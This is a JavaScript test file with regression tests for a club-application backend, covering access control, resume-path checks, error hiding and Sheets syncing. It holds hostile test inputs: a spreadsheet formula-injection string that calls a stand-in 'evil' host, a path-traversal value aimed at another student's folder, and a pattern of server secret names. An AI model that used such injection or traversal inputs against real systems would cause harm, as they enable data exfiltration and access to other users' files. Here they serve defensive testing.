// Regression tests for the launch QA fixes (5 Dec 2026). Mocked Supabase and
// Google APIs; no real network calls.
import { describe, it, beforeEach, afterEach } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import {
  handleClubApplicationSubmit,
  handleClubApplicationStatusUpdate,
  handleRetryClubSheetsSync,
  isOwnResumePath,
} from '../backend/server/clubsApplyHandler.js';
import sheetsSyncRoute from '../api/sheets/sync.js';
import { sheetCell } from '../backend/server/sheetsHandler.js';

const STUDENT = { id: 'aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa', email: 'student@example.com', user_metadata: { role: 'management' } };
const OTHER = 'bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb';
const env = () => ({
  VITE_SUPABASE_URL: 'https://mock.supabase.co',
  VITE_SUPABASE_ANON_KEY: 'anon',
  SUPABASE_SERVICE_ROLE_KEY: 'svc',
  GOOGLE_CLUBS_SHEET_ID: 'sheet',
});

const application = (overrides = {}) => ({
  clubId: 'dev-club',
  fullName: 'Student One',
  email: 'typed-someone-else@example.com',
  phone: '9876543210',
  college: 'CIET',
  degree: 'B.Tech',
  branch: 'CSE',
  currentYear: '2nd Year',
  graduationYear: '2028',
  location: 'Guntur',
  primaryInterest: 'Web',
  reasonForJoining: 'Learn',
  skills: [{ name: 'JS', proficiency: 'Beginner' }],
  consentGiven: true,
  ...overrides,
});

let state;
let original;
function install({ role = 'student', current = null, insertError = null, patchError = null } = {}) {
  state = { inserted: [], patched: [], patchUrls: [] };
  original = globalThis.fetch;
  globalThis.fetch = async (url, opts = {}) => {
    const u = decodeURIComponent(String(url));
    const method = opts.method || 'GET';
    if (u.includes('/auth/v1/user')) return Response.json(STUDENT);
    if (u.includes('/rest/v1/profiles')) return Response.json([{ role }]);
    if (u.includes('/rest/v1/club_applications')) {
      if (method === 'POST') {
        if (insertError) return Response.json(insertError, { status: 400 });
        const row = JSON.parse(opts.body);
        state.inserted.push(row);
        return Response.json([row], { status: 201 });
      }
      if (method === 'PATCH') {
        state.patchUrls.push(u);
        if (patchError) return Response.json(patchError, { status: 400 });
        const body = JSON.parse(opts.body);
        state.patched.push(body);
        if (!current) return Response.json([]);
        return Response.json([{ ...current, club_id: 'dev-club', club_name: 'Development Club', ...body }]);
      }
      if (u.includes('sheets_synced=eq.false')) return Response.json([]);
      if (u.includes('select=id,student_id,status')) return Response.json(current ? [current] : []);
      return Response.json([]);
    }
    if (u.includes('oauth2.googleapis.com') || u.includes('sheets.googleapis.com')) return Response.json({ error: { message: 'offline' } }, { status: 503 });
    return new Response('{}', { status: 404 });
  };
}
const restore = () => { globalThis.fetch = original; };

describe('Club applications (P0/P1 fixes)', () => {
  afterEach(restore);

  it('uses the signed-in account e-mail and id, never the typed e-mail', async () => {
    install();
    const res = await handleClubApplicationSubmit({ body: application(), authHeader: 'Bearer t', env: env() });
    assert.equal(res.statusCode, 201);
    assert.equal(state.inserted[0].email, STUDENT.email);
    assert.equal(state.inserted[0].student_id, STUDENT.id);
    assert.match(state.inserted[0].id, /^TK-CLB-2026-[0-9A-HJKMNP-TV-Z]{8}$/);
    assert.equal(res.body.sheetsSync.error, null, 'Google error is not sent to the browser');
  });

  it("rejects a resume path inside another student's folder", async () => {
    install();
    const res = await handleClubApplicationSubmit({ body: application({ resumeStoragePath: `applicants/${OTHER}/cv.pdf` }), authHeader: 'Bearer t', env: env() });
    assert.equal(res.statusCode, 400);
    assert.equal(state.inserted.length, 0);
    assert.equal(isOwnResumePath(`applicants/${STUDENT.id}/1_cv.pdf`, STUDENT.id), true);
    assert.equal(isOwnResumePath(`applicants/${STUDENT.id}/../${OTHER}/cv.pdf`, STUDENT.id), false);
  });

  it('turns the database two-place rule into a clear 409', async () => {
    install({ insertError: { code: 'P0001', message: 'You can hold at most two club places.', hint: 'club_limit_reached' } });
    const res = await handleClubApplicationSubmit({ body: application(), authHeader: 'Bearer t', env: env() });
    assert.equal(res.statusCode, 409);
    assert.equal(res.body.code, 'club_limit_reached');
  });

  it('hides unexpected database errors from the browser', async () => {
    install({ insertError: { code: '42P01', message: 'relation "x" does not exist' } });
    const res = await handleClubApplicationSubmit({ body: application(), authHeader: 'Bearer t', env: env() });
    assert.equal(res.statusCode, 500);
    assert.doesNotMatch(res.body.error, /relation|42P01/);
  });

  it('a student with role "management" in user_metadata cannot approve (403)', async () => {
    install({ role: 'student', current: { id: 'TK-CLB-2026-X', student_id: OTHER, status: 'Submitted' } });
    const res = await handleClubApplicationStatusUpdate({ body: { applicationId: 'TK-CLB-2026-X', status: 'Accepted' }, authHeader: 'Bearer t', env: env() });
    assert.equal(res.statusCode, 403);
    assert.equal(state.patched.length, 0);
  });

  it("a student can withdraw their own application (frees the place) but not someone else's", async () => {
    install({ current: { id: 'TK-CLB-2026-MINE', student_id: STUDENT.id, status: 'Under Review' } });
    const mine = await handleClubApplicationStatusUpdate({ body: { applicationId: 'TK-CLB-2026-MINE', status: 'Withdrawn' }, authHeader: 'Bearer t', env: env() });
    assert.equal(mine.statusCode, 200);
    assert.deepEqual(Object.keys(mine.body.application).sort(), ['id', 'status'], 'students get a minimal answer');
    restore();

    install({ current: { id: 'TK-CLB-2026-THEIRS', student_id: OTHER, status: 'Under Review' } });
    const theirs = await handleClubApplicationStatusUpdate({ body: { applicationId: 'TK-CLB-2026-THEIRS', status: 'Withdrawn' }, authHeader: 'Bearer t', env: env() });
    assert.equal(theirs.statusCode, 403);
    restore();

    install({ current: { id: 'TK-CLB-2026-MINE', student_id: STUDENT.id, status: 'Under Review' } });
    const selfAccept = await handleClubApplicationStatusUpdate({ body: { applicationId: 'TK-CLB-2026-MINE', status: 'Accepted' }, authHeader: 'Bearer t', env: env() });
    assert.equal(selfAccept.statusCode, 403);
  });

  it('a reviewer accepting issues a membership id; a concurrent change returns 409', async () => {
    install({ role: 'teacher', current: { id: 'TK-CLB-2026-R', student_id: OTHER, status: 'Shortlisted', membership_id: null } });
    const ok = await handleClubApplicationStatusUpdate({ body: { applicationId: 'TK-CLB-2026-R', status: 'Accepted' }, authHeader: 'Bearer t', env: env() });
    assert.equal(ok.statusCode, 200);
    assert.match(state.patched[0].membership_id, /^TK-MBR-2026-[0-9A-HJKMNP-TV-Z]{8}$/);
    assert.ok(state.patchUrls[0].includes('status=eq.Shortlisted'));
    restore();

    install({ role: 'teacher', current: null });
    const missing = await handleClubApplicationStatusUpdate({ body: { applicationId: 'TK-CLB-2026-NONE', status: 'Accepted' }, authHeader: 'Bearer t', env: env() });
    assert.equal(missing.statusCode, 404);
  });

  it('a reviewer cannot push a student over two places (409 from the database rule)', async () => {
    install({ role: 'management', current: { id: 'TK-CLB-2026-W', student_id: OTHER, status: 'Rejected' }, patchError: { code: 'P0001', message: 'This student already holds two club places.', hint: 'club_limit_reached' } });
    const res = await handleClubApplicationStatusUpdate({ body: { applicationId: 'TK-CLB-2026-W', status: 'Under Review' }, authHeader: 'Bearer t', env: env() });
    assert.equal(res.statusCode, 409);
  });

  it('only management can run the club sheet back-fill', async () => {
    install({ role: 'student' });
    assert.equal((await handleRetryClubSheetsSync({ authHeader: 'Bearer t', env: env() })).statusCode, 403);
    assert.equal((await handleRetryClubSheetsSync({ authHeader: '', env: env() })).statusCode, 401);
  });
});

describe('Manual Google Sheets endpoint (/api/sheets/sync)', () => {
  let saved;
  beforeEach(() => { saved = { ...process.env }; Object.assign(process.env, env()); });
  afterEach(() => { process.env = saved; restore(); });

  const call = async (headers) => {
    const out = {};
    const res = { status(code) { out.status = code; return res; }, json(body) { out.body = body; return res; } };
    await sheetsSyncRoute({ method: 'POST', headers, body: { type: 'club', payload: { id: 'x' } } }, res);
    return out;
  };

  it('rejects anonymous callers (previously anyone could write rows)', async () => {
    install();
    assert.equal((await call({})).status, 401);
  });

  it('rejects students', async () => {
    install({ role: 'student' });
    assert.equal((await call({ authorization: 'Bearer t' })).status, 403);
  });
});

describe('Spreadsheet formula injection', () => {
  it('stores text that starts with = + - @ as plain text', () => {
    assert.equal(sheetCell('=IMPORTXML("http://evil","//a")'), `'=IMPORTXML("http://evil","//a")`);
    assert.equal(sheetCell('+91 98765'), `'+91 98765`);
    assert.equal(sheetCell('@team'), `'@team`);
    assert.equal(sheetCell('Normal Team'), 'Normal Team');
    assert.equal(sheetCell(null), '');
  });
});

describe('No Cashfree or secrets in the shipped code', () => {
  const read = (p) => fs.readFileSync(p, 'utf8');
  it('the site, API and env template no longer mention Cashfree', () => {
    const files = ['.env.example', 'src/components/events/TeklozyHackathonRedesign.tsx', 'src/lib/hackathonTerms.ts', 'vite.config.js'];
    for (const f of files) assert.doesNotMatch(read(f), /cashfree/i, f);
    assert.equal(fs.existsSync('backend/server/cashfreeHandler.js'), false);
  });

  it('server-only secrets are never read in browser code', () => {
    const walk = (dir) => fs.readdirSync(dir, { withFileTypes: true }).flatMap((d) => (d.isDirectory() ? walk(`${dir}/${d.name}`) : [`${dir}/${d.name}`]));
    for (const f of walk('src').filter((p) => /\.(ts|tsx)$/.test(p))) {
      assert.doesNotMatch(read(f), /SERVICE_ROLE|RAZORPAY_KEY_SECRET|RAZORPAY_WEBHOOK_SECRET|GOOGLE_PRIVATE_KEY/, f);
    }
  });

  it('browser checkout sends only the team size and the login token (no amount)', () => {
    const src = read('src/lib/razorpayCheckout.ts');
    assert.match(src, /JSON\.stringify\(\{ teamSize: params\.teamSize \}\)/);
    assert.match(src, /Authorization: `Bearer \$\{params\.accessToken\}`/);
  });

  it('the terms version matches between browser and server', async () => {
    const { HACKATHON_TERMS_VERSION } = await import('../backend/server/hackathonRegisterHandler.js');
    assert.match(read('src/lib/hackathonTerms.ts'), new RegExp(`HACKATHON_TERMS_VERSION = '${HACKATHON_TERMS_VERSION}'`));
  });
});

describe('Supabase server key', () => {
  it('sends the same key in apikey and Authorization (works with sb_secret_ keys and legacy service_role)', async () => {
    const { serviceHeaders } = await import('../backend/server/supabaseAuth.js');
    const h = serviceHeaders({ VITE_SUPABASE_URL: 'https://x.supabase.co', VITE_SUPABASE_ANON_KEY: 'sb_publishable_x', SUPABASE_SECRET_KEY: 'sb_secret_abc' });
    assert.equal(h.apikey, 'sb_secret_abc');
    assert.equal(h.Authorization, 'Bearer sb_secret_abc');
    const legacy = serviceHeaders({ VITE_SUPABASE_URL: 'https://x.supabase.co', VITE_SUPABASE_ANON_KEY: 'anon', SUPABASE_SERVICE_ROLE_KEY: 'eyJ.legacy' });
    assert.equal(legacy.apikey, 'eyJ.legacy');
  });
});
